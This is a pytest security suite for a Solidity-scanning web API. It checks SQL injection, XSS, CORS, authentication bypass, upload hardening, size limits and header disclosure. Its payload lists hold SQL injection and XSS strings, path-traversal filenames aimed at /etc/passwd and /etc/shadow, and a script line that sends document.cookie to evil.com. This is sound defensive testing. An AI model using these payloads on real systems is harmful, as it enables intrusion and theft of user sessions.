"""
BlockScope Security Test Suite
===============================
Covers:
  1. SQL Injection tests
  2. XSS attack tests
  3. Cross-origin request tests
  4. Authentication bypass tests
  5. File upload security tests
  6. Request body size limit
  7. Response headers and information disclosure

Run with:
    cd backend
    pytest tests/test_security.py -v --tb=short -m security
"""

import io
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

# ---------------------------------------------------------------------------
# Path bootstrap
# ---------------------------------------------------------------------------
BACKEND_DIR = Path(__file__).resolve().parent.parent
REPO_ROOT = BACKEND_DIR.parent
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

os.environ.setdefault("ENVIRONMENT", "testing")
os.environ.setdefault("TESTING", "True")
os.environ.setdefault("DEBUG", "False")
os.environ.setdefault("DATABASE_URL", "sqlite:///./test_security.db")

# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------
# NOTE: test_engine, db_session, app_instance, and client are intentionally
# NOT re-declared here.  They are provided by backend/tests/conftest.py and
# inherited automatically.  Duplicating them caused two isolated fixture trees
# (each with its own SQLite file), wasted resources, and triggered
# "fixture already defined" warnings (Issue #10 — P2).


# Headers that SecurityHeadersMiddleware sets on every response.
SECURITY_HEADERS = (
    "X-Frame-Options",
    "X-Content-Type-Options",
    "X-XSS-Protection",
    "Referrer-Policy",
    "Content-Security-Policy",
    "Permissions-Policy",
)

# Minimal valid Solidity contract
VALID_SOL = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract Safe { uint256 public x; function set(uint256 v) public { x = v; } }
"""

# ============================================================================
# 1. SQL INJECTION TESTS
# ============================================================================


@pytest.mark.security
class TestSQLInjection:
    """Verify that all inputs are sanitised and ORM-parameterised; no raw SQL."""

    SQL_PAYLOADS = [
        "'; DROP TABLE scans; --",
        "1' OR '1'='1",
        "1; SELECT * FROM api_keys; --",
        "' UNION SELECT NULL, NULL, NULL --",
        "admin'--",
        "1' AND SLEEP(5)--",
        '" OR 1=1 --',
        "1'; INSERT INTO scans(contract_name) VALUES('hacked'); --",
        "contract' OR 'x'='x",
        "\\'; DROP TABLE scans; --",
    ]

    def test_sql_injection_in_contract_name(self, client):
        """Contract name field must not allow SQL injection."""
        for payload in self.SQL_PAYLOADS:
            response = client.post(
                "/api/v1/scan",
                json={"source_code": VALID_SOL, "contract_name": payload},
            )
            # The name is stored through a bound parameter: the scan succeeds.
            assert response.status_code == 200, (
                f"Unexpected status {response.status_code} for payload: {payload!r}"
            )
            # Must not expose raw SQL error messages
            body = response.text.lower()
            assert "sqlite" not in body or "error" not in body, (
                f"Possible SQL error leak for payload: {payload!r}"
            )

    def test_sql_injection_in_scan_id_param(self, client):
        """Path parameter scan_id must be strictly typed as int."""
        sql_ids = ["1 OR 1=1", "1; DROP TABLE scans", "' OR '1'='1'"]
        for bad_id in sql_ids:
            response = client.get(f"/api/v1/scans/{bad_id}")
            assert response.status_code == 422, (
                f"Expected 422 for scan_id={bad_id!r}, got {response.status_code}"
            )

    def test_sql_injection_in_pagination_params(self, client):
        """skip/limit query params must be validated as integers."""
        malicious_params = [
            {"skip": "0 OR 1=1", "limit": "10"},
            {"skip": "0", "limit": "10; DROP TABLE scans"},
            {"skip": "-1 UNION SELECT 1,2,3", "limit": "10"},
        ]
        for params in malicious_params:
            response = client.get("/api/v1/scans", params=params)
            # The values are not integers, so validation refuses them before
            # any query is built.
            assert response.status_code == 422, (
                f"Unexpected {response.status_code} for params={params}"
            )

    def test_sql_injection_in_source_code(self, client):
        """Source code containing SQL strings must be stored safely, not executed."""
        sql_in_source = VALID_SOL + "\n// ' OR '1'='1'; DROP TABLE scans; --"
        response = client.post(
            "/api/v1/scan",
            json={"source_code": sql_in_source, "contract_name": "SQLTest"},
        )
        # The source is stored as data: the scan succeeds and the table is
        # still there afterwards.
        assert response.status_code == 200
        list_response = client.get("/api/v1/scans")
        assert list_response.status_code == 200
        assert list_response.json()["total"] >= 1

    def test_orm_parameterisation_prevents_injection(self, db_session):
        """ORM query helpers must use parameterised statements."""
        from app.core.database import get_by_id
        from app.models.scan import Scan
        # Passing a non-existent ID should return None, not raise
        result = get_by_id(db_session, Scan, 999999)
        assert result is None


# ============================================================================
# 2. XSS ATTACK TESTS
# ============================================================================

@pytest.mark.security
class TestXSSProtection:
    """Verify that XSS payloads are sanitised and security headers are present."""

    XSS_PAYLOADS = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        "<svg/onload=alert(1)>",
        '"><script>alert(String.fromCharCode(88,83,83))</script>',
        "<body onload=alert('XSS')>",
        "';alert('XSS');//",
        "<iframe src='javascript:alert(1)'></iframe>",
        "<<SCRIPT>alert('XSS');//<</SCRIPT>",
        "<input type='text' value='' onfocus='alert(1)' autofocus>",
    ]

    def test_xss_in_contract_name_is_reduced_to_plain_characters(self, client):
        """The stored contract name keeps word characters, spaces, dots and dashes only."""
        for payload in self.XSS_PAYLOADS:
            response = client.post(
                "/api/v1/scan",
                json={"source_code": VALID_SOL, "contract_name": payload},
            )
            assert response.status_code == 200
            name = response.json()["contract_name"]
            assert re.fullmatch(r"[\w\s.-]*", name), (
                f"Unexpected characters in stored name {name!r} for: {payload!r}"
            )

    def test_security_headers_present_on_all_responses(self, client):
        """The security headers are set on success, error and not-found responses."""
        endpoints = ["/", "/health", "/api/v1/scans", "/api/v1/info", "/no-such-route"]
        for endpoint in endpoints:
            response = client.get(endpoint)
            for header in SECURITY_HEADERS:
                assert header in response.headers, (
                    f"Missing header '{header}' on {endpoint}"
                )

    def test_x_content_type_options_nosniff(self, client):
        """X-Content-Type-Options must be 'nosniff'."""
        response = client.get("/")
        val = response.headers.get("X-Content-Type-Options", "")
        assert "nosniff" in val.lower(), (
            f"Expected 'nosniff', got: {val!r}"
        )

    def test_x_frame_options_deny(self, client):
        """X-Frame-Options must prevent embedding in iframes."""
        response = client.get("/")
        val = response.headers.get("X-Frame-Options", "")
        assert val.upper() in ("DENY", "SAMEORIGIN"), (
            f"X-Frame-Options must be DENY or SAMEORIGIN, got: {val!r}"
        )

    def test_xss_in_source_code_stored_safely(self, client):
        """XSS content embedded in Solidity source must not break the JSON response."""
        xss_source = VALID_SOL + '\n// <script>alert("xss")</script>'
        response = client.post(
            "/api/v1/scan",
            json={"source_code": xss_source, "contract_name": "XSSTest"},
        )
        # A comment in Solidity source is not a finding and not an error.
        assert response.status_code == 200
        assert response.json()["contract_name"] == "XSSTest"

    def test_xss_via_file_upload_filename(self, client):
        """A filename with markup is refused; the name is not echoed back."""
        xss_filename = "<script>alert(1)</script>.sol"
        content = VALID_SOL.encode("utf-8")
        response = client.post(
            "/api/v1/scan/file",
            files={"file": (xss_filename, io.BytesIO(content), "text/plain")},
        )
        assert response.status_code == 400
        assert "<script>" not in response.text


# ============================================================================
# 3. CROSS-ORIGIN REQUEST TESTS
# ============================================================================
#
# The API has no cookies or sessions: a key travels in the X-API-Key header,
# which a browser never adds on its own.  What is tested here is that the
# CORS middleware only names the configured origins, and that the endpoints
# which change state need a key.

@pytest.mark.security
class TestCrossOriginRequests:
    """CORS answers and key requirements for state-changing requests."""

    DISALLOWED_ORIGIN = "https://evil.example"

    @staticmethod
    def _allowed_origin():
        from app.core.config import settings

        return settings.CORS_ORIGINS[0]

    def test_preflight_from_disallowed_origin_is_refused(self, client):
        response = client.options(
            "/api/v1/scan",
            headers={"Origin": self.DISALLOWED_ORIGIN, "Access-Control-Request-Method": "POST"},
        )
        assert response.status_code == 400
        assert "Access-Control-Allow-Origin" not in response.headers

    def test_preflight_from_allowed_origin_is_answered(self, client):
        origin = self._allowed_origin()
        response = client.options(
            "/api/v1/scan",
            headers={"Origin": origin, "Access-Control-Request-Method": "POST"},
        )
        assert response.status_code == 200
        assert response.headers["Access-Control-Allow-Origin"] == origin

    def test_preflight_answers_carry_the_security_headers(self, client):
        """The CORS middleware answers a preflight itself; the headers still apply."""
        for origin in (self._allowed_origin(), self.DISALLOWED_ORIGIN):
            response = client.options(
                "/api/v1/scan",
                headers={"Origin": origin, "Access-Control-Request-Method": "POST"},
            )
            for header in SECURITY_HEADERS:
                assert header in response.headers, f"Missing '{header}' for origin {origin}"

    def test_disallowed_origin_is_not_named_in_a_response(self, client):
        """
        The request itself is served (CORS is enforced by the browser), but
        without Access-Control-Allow-Origin the calling page cannot read it.
        """
        response = client.get("/api/v1/scans", headers={"Origin": self.DISALLOWED_ORIGIN})
        assert response.status_code == 200
        assert "Access-Control-Allow-Origin" not in response.headers

    def test_allowed_origin_is_named_in_a_response(self, client):
        origin = self._allowed_origin()
        response = client.get("/api/v1/scans", headers={"Origin": origin})
        assert response.status_code == 200
        assert response.headers["Access-Control-Allow-Origin"] == origin
        assert response.headers["Access-Control-Allow-Origin"] != "*"

    def test_state_changing_endpoint_rejects_no_content_type(self, client):
        """POST /scan must require application/json content-type."""
        response = client.post(
            "/api/v1/scan",
            data="source_code=hello",  # form-encoded, not JSON
        )
        assert response.status_code == 422

    def test_delete_without_api_key_rejected(self, client, db_session):
        """DELETE /scans/{id} without an API key must return 401."""
        # First create a scan record directly
        from app.models.scan import Scan
        from datetime import datetime, timezone
        scan = Scan(
            contract_name="CSRFTest",
            source_code=VALID_SOL,
            vulnerabilities_count=0,
            severity_breakdown={},
            overall_score=100.0,
            summary="test",
            findings=[],
            scanned_at=datetime.now(timezone.utc),
        )
        db_session.add(scan)
        db_session.commit()
        db_session.refresh(scan)

        response = client.delete(f"/api/v1/scans/{scan.id}")
        assert response.status_code == 401
        assert db_session.get(Scan, scan.id) is not None

    def test_cache_invalidation_requires_auth_in_production(self, client):
        """POST /api/v1/cache/invalidate requires an API key outside DEBUG mode."""
        response = client.post("/api/v1/cache/invalidate")
        assert response.status_code == 401


# ============================================================================
# 4. AUTHENTICATION BYPASS TESTS
# ============================================================================

@pytest.mark.security
class TestAuthenticationBypass:
    """Verify that auth controls cannot be bypassed."""

    BYPASS_KEYS = [
        "",
        "null",
        "undefined",
        "' OR '1'='1",
        "admin",
        "true",
        "0",
        "../../../etc/passwd",
        "Bearer fake_token",
        "bsc_" + "A" * 32,   # Valid format but invalid key
    ]

    def test_invalid_api_keys_are_rejected(self, client):
        """A key that is sent but does not validate is refused with 401."""
        for bad_key in self.BYPASS_KEYS:
            if not bad_key:
                continue
            response = client.post(
                "/api/v1/scan",
                json={"source_code": VALID_SOL, "contract_name": "BypassTest"},
                headers={"X-API-Key": bad_key},
            )
            assert response.status_code == 401, (
                f"Invalid API key {bad_key!r} returned {response.status_code}; "
                "an unknown key must never be treated as anonymous or crash the request."
            )

    def test_empty_api_key_header_is_anonymous(self, client):
        """An empty X-API-Key header is the same as sending no key."""
        response = client.post(
            "/api/v1/scan",
            json={"source_code": VALID_SOL, "contract_name": "EmptyKey"},
            headers={"X-API-Key": ""},
        )
        assert response.status_code == 200

    def test_missing_api_key_for_delete_returns_401(self, client, db_session):
        """DELETE without API key must be rejected."""
        response = client.delete("/api/v1/scans/1")
        assert response.status_code == 401

    def test_request_id_header_is_echoed_and_grants_nothing(self, client):
        """X-Request-ID is a correlation value: an operator endpoint still needs a key."""
        response = client.get("/api/v1/info", headers={"X-Request-ID": "admin-request-bypass"})
        assert response.status_code == 401
        assert response.headers["X-Request-ID"] == "admin-request-bypass"

    def test_endpoints_that_take_no_key_ignore_the_header(self, client):
        """
        Only the scan and operator endpoints read X-API-Key.  The health
        endpoints, the root document and the API docs do not, so they answer
        the same with an unknown key as without one.
        """
        for path in ("/", "/health", "/health/live", "/docs", "/openapi.json"):
            response = client.get(path, headers={"X-API-Key": "bsc_not_a_key"})
            assert response.status_code == 200, path

    def test_operator_endpoints_refuse_an_unknown_key(self, client):
        for method, path in (
            ("GET", "/metrics"),
            ("GET", "/api/v1/info"),
            ("GET", "/api/v1/performance"),
            ("POST", "/api/v1/cache/invalidate"),
        ):
            response = client.request(method, path, headers={"X-API-Key": "bsc_not_a_key"})
            assert response.status_code == 401, path

    def test_revoked_api_key_rejected(self, db_session, client):
        """A key that works is refused with 401 once it has been revoked."""
        from app.core.auth import create_api_key, revoke_api_key

        raw_key, api_key_obj = create_api_key(db_session, name="TempKey", tier="free")
        payload = {"source_code": VALID_SOL, "contract_name": "RevokedKeyTest"}

        before = client.post("/api/v1/scan", json=payload, headers={"X-API-Key": raw_key})
        assert before.status_code == 200

        assert revoke_api_key(db_session, api_key_obj.id) is True

        after = client.post("/api/v1/scan", json=payload, headers={"X-API-Key": raw_key})
        assert after.status_code == 401

    # Rate-limit bypass attempts (random X-API-Key values, rotating values,
    # spoofed X-Forwarded-For) are covered in tests/test_rate_limit.py, which
    # runs the limiter with low limits and checks that the 429 arrives.

    def test_negative_scan_id_rejected(self, client):
        """Negative scan IDs must be explicitly rejected."""
        response = client.get("/api/v1/scans/-1")
        assert response.status_code == 400

    def test_zero_scan_id_rejected(self, client):
        """Scan ID of 0 must be rejected (IDs are 1-indexed)."""
        response = client.get("/api/v1/scans/0")
        assert response.status_code == 400

    @pytest.mark.parametrize("scan_id", [2147483648, 2**63, 99999999999999999999999])
    def test_scan_id_beyond_the_column_range_is_rejected(self, client, scan_id):
        """
        The id column is a 32-bit integer.  A larger value used to reach the
        database driver, fail there and come back as a 500.
        """
        response = client.get(f"/api/v1/scans/{scan_id}")
        assert response.status_code == 422

    def test_delete_with_out_of_range_scan_id_is_rejected(self, client, api_key_headers):
        for scan_id, expected in ((99999999999999999999999, 422), (0, 400), (-(2**70), 400)):
            response = client.delete(f"/api/v1/scans/{scan_id}", headers=api_key_headers)
            assert response.status_code == expected, scan_id


# ============================================================================
# 5. FILE UPLOAD SECURITY TESTS
# ============================================================================

@pytest.mark.security
class TestFileUploadSecurity:
    """Verify that the file upload endpoint is hardened against abuse."""

    def test_non_sol_extension_rejected(self, client):
        """Files with disallowed extensions must be rejected."""
        bad_extensions = [".php", ".exe", ".sh", ".py", ".js", ".txt", ".html"]
        for ext in bad_extensions:
            content = b"malicious content"
            response = client.post(
                "/api/v1/scan/file",
                files={"file": (f"malware{ext}", io.BytesIO(content), "text/plain")},
            )
            assert response.status_code == 400, (
                f"Expected rejection for extension {ext}, got {response.status_code}"
            )

    def test_path_traversal_in_filename_rejected(self, client):
        """A filename with a path separator or ``..`` is refused with 400."""
        traversal_names = [
            "../../etc/passwd.sol",
            "../config.sol",
            "/etc/shadow.sol",
            "..\\..\\secret.sol",
        ]
        for name in traversal_names:
            content = VALID_SOL.encode("utf-8")
            response = client.post(
                "/api/v1/scan/file",
                files={"file": (name, io.BytesIO(content), "text/plain")},
            )
            assert response.status_code == 400, f"Unexpected status for: {name!r}"
            assert "path traversal" in response.json()["detail"]

    def test_windows_drive_path_is_reduced_to_the_file_name(self, client):
        """
        The multipart parser keeps only the last component of a filename
        that starts with a drive letter (old browsers sent the full local
        path), so the application sees ``cmd.exe.sol``.  No directory part
        reaches the stored contract name.
        """
        response = client.post(
            "/api/v1/scan/file",
            files={
                "file": (
                    "C:\\Windows\\System32\\cmd.exe.sol",
                    io.BytesIO(VALID_SOL.encode("utf-8")),
                    "text/plain",
                )
            },
        )
        assert response.status_code == 200
        assert response.json()["contract_name"] == "cmd.exe"

    def test_binary_file_rejected(self, client):
        """Binary/non-text files must be rejected."""
        binary_content = bytes(range(256)) * 10  # clearly binary
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("binary.sol", io.BytesIO(binary_content), "application/octet-stream")},
        )
        assert response.status_code == 400

    def test_empty_file_rejected(self, client):
        """Empty files must be rejected with a validation error."""
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("empty.sol", io.BytesIO(b""), "text/plain")},
        )
        assert response.status_code == 400

    def test_null_byte_in_filename_rejected(self, client):
        """
        A filename with a literal null byte is rejected with 400.

        The multipart body is built by hand: httpx percent-encodes control
        characters in ``files=`` filenames, so the byte would never reach
        the server that way.
        """
        body = (
            b"--boundary\r\n"
            b'Content-Disposition: form-data; name="file"; filename="evil\x00.sol"\r\n'
            b"Content-Type: text/plain\r\n\r\n" + VALID_SOL.encode("utf-8") + b"\r\n"
            b"--boundary--\r\n"
        )
        response = client.post(
            "/api/v1/scan/file",
            content=body,
            headers={"Content-Type": "multipart/form-data; boundary=boundary"},
        )
        assert response.status_code == 400
        assert "null byte" in response.json()["detail"]

    def test_double_extension_is_scanned_as_solidity(self, client):
        """
        Only the last extension counts.  ``evil.exe.sol`` is read as text and
        scanned; nothing on the server runs an uploaded file.
        """
        content = VALID_SOL.encode("utf-8")
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("evil.exe.sol", io.BytesIO(content), "text/plain")},
        )
        assert response.status_code == 200
        assert response.json()["contract_name"] == "evil.exe"

    def test_invalid_utf8_file_rejected(self, client):
        """Non-UTF-8 encoded files must be rejected with a clear error."""
        invalid_utf8 = b"\xff\xfe" + "contract C {}".encode("utf-16-le")
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("bad_encoding.sol", io.BytesIO(invalid_utf8), "text/plain")},
        )
        assert response.status_code == 400

    def test_oversized_filename_rejected(self, client):
        """Filenames exceeding max length must be rejected."""
        long_name = "A" * 300 + ".sol"
        content = VALID_SOL.encode("utf-8")
        response = client.post(
            "/api/v1/scan/file",
            files={"file": (long_name, io.BytesIO(content), "text/plain")},
        )
        assert response.status_code == 400
        assert "too long" in response.json()["detail"]

    def test_script_tag_in_sol_file_rejected(self, client):
        """A .sol file whose first 8 KB contain a script tag is refused."""
        malicious_content = VALID_SOL + "\n// <script>fetch('https://evil.com?c='+document.cookie)</script>"
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("inject.sol", io.BytesIO(malicious_content.encode("utf-8")), "text/plain")},
        )
        assert response.status_code == 400
        assert "Suspicious content" in response.json()["detail"]


# ============================================================================
# 6. REQUEST BODY SIZE LIMIT
# ============================================================================

@pytest.mark.security
class TestRequestBodyLimit:
    """A body over MAX_REQUEST_BODY_SIZE is refused with 413 before it is parsed."""

    @staticmethod
    def _oversized():
        from app.core.config import settings

        return "x" * (settings.MAX_REQUEST_BODY_SIZE + 1024)

    def test_oversized_json_body_is_refused(self, client):
        response = client.post(
            "/api/v1/scan", json={"source_code": self._oversized(), "contract_name": "Big"}
        )
        assert response.status_code == 413
        for header in SECURITY_HEADERS:
            assert header in response.headers, header

    def test_oversized_body_without_content_length_is_refused(self, client):
        """A chunked upload declares no length; the bytes are counted as they arrive."""
        payload = self._oversized().encode()

        def chunks():
            yield b'{"contract_name": "Big", "source_code": "'
            for start in range(0, len(payload), 65536):
                yield payload[start : start + 65536]
            yield b'"}'

        response = client.post(
            "/api/v1/scan", content=chunks(), headers={"Content-Type": "application/json"}
        )
        assert response.status_code == 413

    def test_oversized_upload_is_refused(self, client):
        response = client.post(
            "/api/v1/scan/file",
            files={"file": ("big.sol", io.BytesIO(self._oversized().encode()), "text/plain")},
        )
        assert response.status_code == 413

    def test_body_at_the_documented_source_limit_is_not_affected(self, client):
        """500,000 characters, the largest source the API accepts, is far below the cap."""
        source = VALID_SOL + "// " + "a" * (500_000 - len(VALID_SOL) - 3)
        assert len(source) == 500_000
        response = client.post("/api/v1/scan", json={"source_code": source, "contract_name": "Max"})
        assert response.status_code == 200


# ============================================================================
# 7. SECURITY HEADERS & INFORMATION DISCLOSURE
# ============================================================================

@pytest.mark.security
class TestSecurityHeadersAndDisclosure:
    """Verify that security headers are correct and server info is not leaked."""

    def test_uvicorn_is_started_without_server_and_proxy_headers(self):
        """
        uvicorn adds ``Server: uvicorn`` below the application, where no
        middleware can remove it, and by default trusts X-Forwarded-For from
        127.0.0.1.  Both are switched off on the command line, so every
        command that starts the server has to carry the two flags.  The test
        client has no server in front of it; the header itself is checked
        against a running instance by scripts/smoke_test.py.
        """
        files = [
            "docker/Dockerfile.backend.dev",
            "docker/Dockerfile.backend.prod",
            "docker-compose.yml",
            "README.md",
        ]
        commands = []
        for name in files:
            for line in (REPO_ROOT / name).read_text(encoding="utf-8").splitlines():
                if "uvicorn" in line and "app.main:app" in line:
                    commands.append((name, line))
        assert len(commands) >= len(files)
        for name, line in commands:
            assert "--no-server-header" in line, f"{name}: {line.strip()}"
            assert "--no-proxy-headers" in line, f"{name}: {line.strip()}"

    def test_error_responses_dont_leak_stack_traces(self, client):
        """500 errors must not expose Python stack traces to clients."""
        response = client.get("/api/v1/scans/99999999")
        assert "traceback" not in response.text.lower()
        assert "file \"" not in response.text.lower()

    def test_404_response_does_not_reveal_internal_paths(self, client):
        """404 responses must not expose file system paths."""
        response = client.get("/api/v1/nonexistent-endpoint")
        assert "/home/" not in response.text
        assert "c:\\users\\" not in response.text.lower()
        assert "site-packages" not in response.text.lower()

    def test_api_info_needs_a_key_and_returns_no_connection_settings(
        self, client, api_key_headers
    ):
        """/api/v1/info returns a fixed set of fields, none of them a URL or secret."""
        assert client.get("/api/v1/info").status_code == 401

        response = client.get("/api/v1/info", headers=api_key_headers)
        assert response.status_code == 200
        body = response.json()
        assert set(body) == {"name", "version", "environment", "debug", "security", "limits"}
        text = response.text.lower()
        for word in ("password", "secret", "database_url", "redis", "sqlite", "postgresql"):
            assert word not in text

    def test_x_xss_protection_is_switched_off(self, client):
        """
        The legacy browser XSS filter is disabled with ``0``.  Current
        browsers have removed it, and in the ones that still have it the
        blocking mode could be used against a page.
        """
        response = client.get("/")
        assert response.headers["X-XSS-Protection"] == "0"

    def test_openapi_schema_is_not_served_when_docs_are_disabled(self):
        """
        ENABLE_API_DOCS=False removes /openapi.json together with /docs and
        /redoc.  The setting is read when the application is built, so the
        check runs in a fresh interpreter.
        """
        code = (
            "import sys\n"
            f"sys.path.insert(0, {str(BACKEND_DIR)!r})\n"
            "from fastapi.testclient import TestClient\n"
            "from app.main import app\n"
            "client = TestClient(app)\n"
            "print('STATUS', *[client.get(p).status_code"
            " for p in ('/docs', '/redoc', '/openapi.json', '/health/live')])\n"
        )
        result = subprocess.run(
            [sys.executable, "-c", code],
            env=dict(os.environ, ENABLE_API_DOCS="False"),
            capture_output=True,
            text=True,
            timeout=120,
            check=False,
        )
        assert result.returncode == 0, result.stderr[-2000:]
        status_lines = [line for line in result.stdout.splitlines() if line.startswith("STATUS")]
        assert status_lines == ["STATUS 404 404 404 200"]
